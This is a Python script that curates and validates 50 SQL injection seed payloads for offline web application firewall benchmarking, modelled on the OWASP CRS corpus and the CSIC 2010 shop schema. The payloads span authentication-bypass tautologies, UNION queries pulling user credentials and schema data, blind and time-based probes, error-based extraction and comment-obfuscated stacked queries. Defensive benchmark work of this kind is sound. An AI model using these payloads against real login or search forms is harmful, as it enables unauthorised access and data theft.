"""Curate and validate 50 SQL injection benchmark seed payloads for offline WAF evaluation.

Attribution:
    Seed categories and test patterns are inspired by the OWASP ModSecurity Core Rule
    Set (CRS) regression test corpus and the WAF-A-MoLE evaluation methodology
    (Demetrio, Valenza, Costa, Lagorio, and Roli, 2020). Endpoints and query
    parameters mirror the synthetic CSIC 2010 e-commerce schema (Torrano-Gimenez
    et al., 2010).

Usage:
    python src/sqli_seeds.py
"""

import json
from pathlib import Path
from typing import Dict, List, Tuple
import sqlparse

PROJECT_ROOT = Path(__file__).resolve().parent.parent
OUTPUT_PATH = PROJECT_ROOT / "data" / "sqli_seeds_50.json"

# Tuple format: (category, payload, endpoint, param)
RAW_SEEDS: List[Tuple[str, str, str, str]] = [
    # 1. Tautology / authentication bypass (9)
    ("tautology", "' OR 1=1 -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("tautology", "' OR 'a'='a' -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("tautology", "admin' OR 1=1 #", "/tienda1/publico/autenticar.jsp", "login"),
    ("tautology", "' OR '1'='1' /*", "/tienda1/publico/autenticar.jsp", "pwd"),
    ("tautology", "') OR ('1'='1", "/tienda1/publico/autenticar.jsp", "login"),
    ("tautology", "1 OR 1=1", "/tienda1/publico/anadir.jsp", "id"),
    ("tautology", "' OR TRUE -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("tautology", "' OR 2>1 -- ", "/tienda1/miembros/editar.jsp", "login"),
    ("tautology", "admin') OR ('x'='x", "/tienda1/publico/autenticar.jsp", "login"),
    # 2. UNION SELECT extraction (9)
    ("union_select", "' UNION SELECT NULL, NULL -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("union_select", "' UNION SELECT 1, 2, 3 -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("union_select", "' UNION ALL SELECT 1, username, password FROM users -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("union_select", "1 UNION SELECT table_name, column_name FROM information_schema.columns -- ", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("union_select", "' UNION SELECT NULL, version() -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("union_select", "' UNION SELECT database(), user() -- ", "/tienda1/publico/anadir.jsp", "nombre"),
    ("union_select", "-1 UNION ALL SELECT 1, 2, 3, 4 -- ", "/tienda1/publico/anadir.jsp", "id"),
    ("union_select", "') UNION SELECT 1, schema_name FROM information_schema.schemata -- ", "/tienda1/publico/buscar.jsp", "buscar"),
    ("union_select", "' UNION DISTINCT SELECT 1, @@version -- ", "/tienda1/publico/registro.jsp", "login"),
    # 3. Boolean-blind probes (8)
    ("boolean_blind", "' AND 1=1 -- ", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("boolean_blind", "' AND 1=2 -- ", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("boolean_blind", "1 AND 1=1", "/tienda1/publico/anadir.jsp", "id"),
    ("boolean_blind", "' AND SUBSTRING(version(),1,1)='5' -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("boolean_blind", "' AND ASCII(SUBSTR(database(),1,1))>64 -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("boolean_blind", "' AND LENGTH(user())>3 -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("boolean_blind", "1 AND (SELECT COUNT(*) FROM users)>0", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("boolean_blind", "' AND EXISTS(SELECT 1 FROM users WHERE login='admin') -- ", "/tienda1/publico/autenticar.jsp", "login"),
    # 4. Time-based blind probes (8)
    ("time_blind", "' OR SLEEP(5) -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("time_blind", "1 AND SLEEP(5)", "/tienda1/publico/anadir.jsp", "id"),
    ("time_blind", "' AND IF(1=1, SLEEP(5), 0) -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("time_blind", "'; WAITFOR DELAY '0:0:5' -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("time_blind", "1; WAITFOR DELAY '0:0:5'", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("time_blind", "' OR pg_sleep(5) -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("time_blind", "' AND BENCHMARK(1000000, MD5('test')) -- ", "/tienda1/publico/registro.jsp", "login"),
    ("time_blind", "' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END) -- ", "/tienda1/publico/pagar.jsp", "ntc"),
    # 5. Error-based probes (8)
    ("error_based", "' AND EXTRACTVALUE(1, CONCAT(0x7e, version())) -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("error_based", "' AND UPDATEXML(1, CONCAT(0x7e, user()), 1) -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("error_based", "' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT(version(), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) a) -- ", "/tienda1/publico/anadir.jsp", "nombre"),
    ("error_based", "1 AND CAST((SELECT version()) AS INT)=1", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("error_based", "' AND CONVERT(INT, (SELECT @@version))=1 -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("error_based", "' HAVING 1=1 -- ", "/tienda1/publico/buscar.jsp", "buscar"),
    ("error_based", "' GROUP BY 1, 2, 3 HAVING 1=1 -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("error_based", "1 ORDER BY 999 -- ", "/tienda1/publico/anadir.jsp", "id"),
    # 6. Stacked and inline-comment queries (8)
    ("stacked_comment", "'; SELECT 1 -- ", "/tienda1/publico/autenticar.jsp", "login"),
    ("stacked_comment", "1; SELECT version() -- ", "/tienda1/publico/caracteristicas.jsp", "id"),
    ("stacked_comment", "'; SELECT current_user -- ", "/tienda1/miembros/editar.jsp", "login"),
    ("stacked_comment", "1; SELECT 1, 2, 3 /* end */", "/tienda1/publico/anadir.jsp", "id"),
    ("stacked_comment", "admin'/*comment*/OR/*comment*/'1'='1", "/tienda1/publico/autenticar.jsp", "login"),
    ("stacked_comment", "'/**/UNION/**/SELECT/**/1,2 -- ", "/tienda1/publico/buscar.jsp", "nombre"),
    ("stacked_comment", "'; SELECT table_name FROM information_schema.tables LIMIT 1 -- ", "/tienda1/publico/registro.jsp", "email"),
    ("stacked_comment", "1; SELECT COUNT(*) FROM information_schema.schemata #", "/tienda1/publico/pagar.jsp", "ntc"),
]


def validate_sqli_payload(payload: str) -> bool:
    """Validate SQL payload structure using sqlparse standalone and in query context."""
    if not payload or not payload.strip():
        return False

    parsed_direct = sqlparse.parse(payload)
    if not parsed_direct:
        return False

    direct_tokens = [
        tok for stmt in parsed_direct for tok in stmt.flatten() if not tok.is_whitespace
    ]
    if not direct_tokens:
        return False

    # Validate embedding into a synthetic parameterized WHERE clause context
    stripped = payload.lstrip()
    if stripped.startswith(("'", "admin'", "')")) or "'" in stripped[:8]:
        wrapped = f"SELECT * FROM items WHERE (col = '{payload}')"
    else:
        wrapped = f"SELECT * FROM items WHERE id = {payload}"

    parsed_wrapped = sqlparse.parse(wrapped)
    if not parsed_wrapped:
        return False
    wrapped_tokens = [
        tok for stmt in parsed_wrapped for tok in stmt.flatten() if not tok.is_whitespace
    ]
    # Must contain more tokens than the template wrapper alone
    return len(wrapped_tokens) > 8


def build_seeds(output_path: Path = OUTPUT_PATH) -> List[Dict[str, object]]:
    """Validate all 50 SQLi seed payloads and write data/sqli_seeds_50.json."""
    assert len(RAW_SEEDS) == 50, f"Expected 50 seeds, found {len(RAW_SEEDS)}"

    seen_payloads = set()
    seeds: List[Dict[str, object]] = []

    for idx, (category, payload, endpoint, param) in enumerate(RAW_SEEDS, start=1):
        norm_key = payload.strip()
        if norm_key in seen_payloads:
            raise ValueError(f"Duplicate seed payload detected: {payload!r}")
        seen_payloads.add(norm_key)

        is_valid = validate_sqli_payload(payload)
        if not is_valid:
            raise ValueError(f"Seed SQLI-{idx:02d} failed sqlparse validation: {payload!r}")

        seeds.append(
            {
                "id": f"SQLI-{idx:02d}",
                "category": category,
                "payload": payload,
                "endpoint": endpoint,
                "param": param,
                "sqlparse_valid": True,
            }
        )

    output_path.parent.mkdir(parents=True, exist_ok=True)
    output_path.write_text(json.dumps(seeds, indent=2) + "\n", encoding="utf-8")

    cat_counts: Dict[str, int] = {}
    for item in seeds:
        cat = str(item["category"])
        cat_counts[cat] = cat_counts.get(cat, 0) + 1
    print(f"[OK] Saved {len(seeds)} validated SQLi seeds to {output_path}")
    print(f"[CATEGORIES] {cat_counts}")
    return seeds


def main() -> int:
    build_seeds()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
